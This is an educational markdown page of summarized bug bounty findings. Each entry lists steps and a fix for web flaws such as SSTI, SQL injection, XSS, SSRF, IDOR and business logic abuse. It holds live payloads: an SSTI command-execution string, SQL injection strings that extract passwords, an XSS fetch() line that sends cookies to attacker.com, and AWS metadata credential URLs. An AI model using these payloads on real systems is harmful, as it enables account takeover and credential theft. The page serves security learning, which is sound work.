# Bug Bounty Writeups

> Summarized real-world vulnerability discoveries and exploitation techniques.

## Overview

This section contains summarized examples of bug bounty findings across various vulnerability categories. These are educational summaries based on common patterns found in public disclosures.

## Table of Contents

- [High-Severity Findings](#high-severity-findings)
- [Authentication Vulnerabilities](#authentication-vulnerabilities)
- [Authorization Issues](#authorization-issues)
- [Injection Vulnerabilities](#injection-vulnerabilities)
- [Business Logic Flaws](#business-logic-flaws)
- [API Vulnerabilities](#api-vulnerabilities)
- [Chain Vulnerabilities](#chain-vulnerabilities)

---

## High-Severity Findings

### Account Takeover via Password Reset

**Vulnerability**: Host header injection in password reset flow

**Impact**: Account takeover of any user

**Steps**:
1. Initiate password reset for victim email
2. Intercept password reset request
3. Modify Host header to attacker-controlled domain
4. Password reset link sent to victim contains attacker's domain
5. When victim clicks, token is leaked to attacker
6. Use token to reset victim's password

**Fix**: Validate Host header against whitelist, use absolute URLs in emails

---

### RCE via SSTI in Template Engine

**Vulnerability**: Server-Side Template Injection in user-controlled input

**Impact**: Remote code execution on server

**Steps**:
1. Identified template rendering in profile name field
2. Tested with `{{7*7}}` - reflected as `49`
3. Escalated to `{{config.items()}}` to leak configuration
4. Final payload: `{{''.__class__.__mro__[1].__subclasses__()[396]('cat /etc/passwd',shell=True,stdout=-1).communicate()}}`
5. Achieved command execution

**Fix**: Never render user input directly in templates, use sandboxed environments

---

### SQL Injection to Database Dump

**Vulnerability**: Second-order SQL injection in search history

**Impact**: Full database access including credentials

**Steps**:
1. Found search history feature stores queries
2. Injected payload in search: `admin' UNION SELECT 1,2,3--`
3. Payload stored in database
4. When viewing search history, payload executed
5. Refined to extract data: `admin' UNION SELECT username,password,email FROM users--`
6. Dumped entire user table

**Fix**: Use parameterized queries, validate all database inputs

---

## Authentication Vulnerabilities

### 2FA Bypass via Response Manipulation

**Vulnerability**: Client-side 2FA validation

**Impact**: Complete 2FA bypass

**Steps**:
1. Login with valid credentials
2. Enter incorrect 2FA code
3. Intercept response: `{"success": false, "2fa_valid": false}`
4. Modify to: `{"success": true, "2fa_valid": true}`
5. Gained access without valid 2FA code

**Fix**: Validate 2FA server-side, don't trust client responses

---

### JWT Algorithm Confusion

**Vulnerability**: JWT accepts multiple signing algorithms

**Impact**: Authentication bypass

**Steps**:
1. Captured valid JWT signed with RS256
2. Changed algorithm to HS256 in header
3. Signed token using public key as HMAC secret
4. Server accepted modified token
5. Escalated privileges by changing role claim

**Fix**: Explicitly validate expected algorithm, use strong secrets

---

### OAuth Token Disclosure

**Vulnerability**: Access token in Referer header

**Impact**: Account takeover via leaked tokens

**Steps**:
1. OAuth flow redirects to: `callback?access_token=SECRET`
2. Page contains external resources (images, scripts)
3. Access token leaked in Referer header to third parties
4. Attacker controls external resource can steal tokens

**Fix**: Use POST for token delivery, don't include tokens in URLs

---

## Authorization Issues

### IDOR in API Endpoints

**Vulnerability**: Missing authorization checks on user data

**Impact**: Access to any user's private information

**Steps**:
1. Logged in as user A (ID: 1000)
2. Found endpoint: `/api/user/1000/orders`
3. Changed to `/api/user/1001/orders`
4. Received user 1001's order history
5. Enumerated all user IDs to extract data

**Fix**: Implement proper authorization checks, validate user ownership

---

### Vertical Privilege Escalation

**Vulnerability**: Admin functions accessible to regular users

**Impact**: Unauthorized administrative actions

**Steps**:
1. Discovered admin panel at `/admin`
2. Regular user session denied access (HTTP 403)
3. Found API endpoint: `/api/admin/users`
4. Accessed directly - no authorization check
5. Could modify any user's account including roles

**Fix**: Implement function-level access control on all endpoints

---

### Mass Assignment Vulnerability

**Vulnerability**: Unfiltered parameter binding

**Impact**: Privilege escalation

**Steps**:
1. Profile update API accepts JSON: `{"name": "John", "email": "john@example.com"}`
2. Added parameter: `{"name": "John", "email": "john@example.com", "role": "admin"}`
3. Server accepted and updated role field
4. Account escalated to admin privileges

**Fix**: Whitelist allowed parameters, never bind directly to models

---

## Injection Vulnerabilities

### Blind SQL Injection via Cookie

**Vulnerability**: Unsanitized cookie value in SQL query

**Impact**: Database extraction

**Steps**:
1. Found tracking cookie: `session_id=abc123`
2. Modified to: `session_id=abc123' AND SLEEP(5)--`
3. Response delayed by 5 seconds - confirmed injection
4. Extracted data character-by-character using time delays
5. Final payload: `session_id=abc123' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='a',SLEEP(5),0)--`

**Fix**: Use parameterized queries for all database interactions

---

### XSS to Session Hijacking

**Vulnerability**: Stored XSS in comment field

**Impact**: Account compromise of all viewers

**Steps**:
1. Posted comment: `<script>fetch('https://attacker.com?c='+document.cookie)</script>`
2. XSS stored and executed for all users viewing the page
3. Collected session cookies from multiple users
4. Used cookies to hijack accounts

**Fix**: Sanitize all user input, implement CSP, use HTTPOnly cookies

---

### SSRF to AWS Metadata Access

**Vulnerability**: Unvalidated URL in image fetch feature

**Impact**: AWS credentials exposure

**Steps**:
1. Found feature to fetch external images via URL
2. Tested with: `http://169.254.169.254/latest/meta-data/`
3. Server fetched and returned metadata
4. Retrieved IAM credentials: `http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name`
5. Used credentials to access AWS resources

**Fix**: Validate and whitelist URLs, block internal IP ranges

---

## Business Logic Flaws

### Race Condition in Coupon System

**Vulnerability**: No atomicity in coupon validation

**Impact**: Unlimited use of single-use coupons

**Steps**:
1. Found single-use $100 discount coupon
2. Created 10 orders simultaneously
3. Applied same coupon code to all orders
4. All orders processed with discount before coupon marked as used
5. Received $1000 discount from $100 coupon

**Fix**: Use database transactions, implement atomic operations

---

### Price Manipulation via Parameter Tampering

**Vulnerability**: Client-side price calculation

**Impact**: Purchase items for arbitrary prices

**Steps**:
1. Added $1000 item to cart
2. Intercepted checkout request
3. Modified: `{"item_id": 123, "price": 1000}` to `{"item_id": 123, "price": 1}`
4. Order processed at $1 instead of $1000

**Fix**: Always calculate prices server-side, never trust client input

---

### Negative Quantity Exploit

**Vulnerability**: Lack of input validation

**Impact**: Gaining money instead of spending

**Steps**:
1. Added item to cart with quantity: `-10`
2. Checkout calculated total as negative amount
3. Account credited instead of debited
4. Repeated to accumulate unlimited funds

**Fix**: Validate all numeric inputs, enforce positive quantities

---

## API Vulnerabilities

### GraphQL Introspection Enabled

**Vulnerability**: Exposed GraphQL schema

**Impact**: Complete API structure disclosure

**Steps**:
1. Found GraphQL endpoint at `/graphql`
2. Sent introspection query: `{__schema{types{name,fields{name}}}}`
3. Received complete schema including internal mutations
4. Discovered admin-only mutations like `deleteUser`
5. Executed unauthorized operations

**Fix**: Disable introspection in production, implement proper authorization

---

### API Rate Limit Bypass

**Vulnerability**: Rate limiting based on IP only

**Impact**: Brute-force attacks, resource abuse

**Steps**:
1. API limited to 100 requests per IP
2. Added `X-Forwarded-For: 1.1.1.1` header
3. Rate limit reset for new "IP"
4. Automated header rotation to bypass limits entirely
5. Successfully brute-forced login credentials

**Fix**: Implement rate limiting per user/session, validate proxy headers

---

### Insecure Direct Object Reference in API

**Vulnerability**: Predictable resource IDs without authorization

**Impact**: Access to all user documents

**Steps**:
1. API endpoint: `/api/document/12345/download`
2. ID sequential and predictable
3. Iterated through IDs: 12344, 12345, 12346...
4. Downloaded thousands of private documents
5. No authorization check per document

**Fix**: Use UUIDs, implement authorization for every resource access

---

## Chain Vulnerabilities

### Open Redirect + OAuth = Account Takeover

**Vulnerability Chain**: Open redirect + OAuth token leak

**Impact**: Full account takeover

**Steps**:
1. Found open redirect: `https://target.com/redirect?url=https://evil.com`
2. OAuth callback included: `https://target.com/redirect?url=...&token=SECRET`
3. Chained vulnerabilities: OAuth callback → open redirect → attacker site
4. Token leaked to attacker via redirect
5. Used token to access victim account

**Fix**: Validate redirect URLs, use POST for sensitive data

---

### CSRF + XSS = Persistent Backdoor

**Vulnerability Chain**: CSRF to inject XSS payload

**Impact**: Persistent admin backdoor

**Steps**:
1. Found CSRF in admin panel user creation
2. Created CSRF form to add admin user with XSS in profile
3. Victim admin processed request
4. New admin account created with stored XSS
5. XSS executed whenever admin panel accessed

**Fix**: Implement CSRF tokens, sanitize all inputs

---

### IDOR + Mass Assignment = Total Takeover

**Vulnerability Chain**: IDOR + parameter pollution

**Impact**: Takeover any account, gain admin access

**Steps**:
1. Found IDOR in profile update: `/api/user/1000/update`
2. Changed to victim ID: `/api/user/1001/update`
3. Added mass assignment: `{"email": "attacker@evil.com", "role": "admin"}`
4. Took over victim account with admin privileges

**Fix**: Validate authorization, whitelist parameters

---

## Key Takeaways from Writeups

1. **Test everything** - Every parameter, header, and endpoint is potential attack surface
2. **Chain vulnerabilities** - Low-severity bugs can combine into critical impact
3. **Think like an attacker** - What's the worst that could happen?
4. **Document thoroughly** - Clear writeups get better bounties
5. **Understand the business** - Logic flaws often have highest impact
6. **Automate when possible** - Many findings discovered through automated testing
7. **Stay persistent** - The best findings often require deep investigation

---

**Next Steps**: Apply these patterns while testing. Check [Tools](../tools/) for implementation.
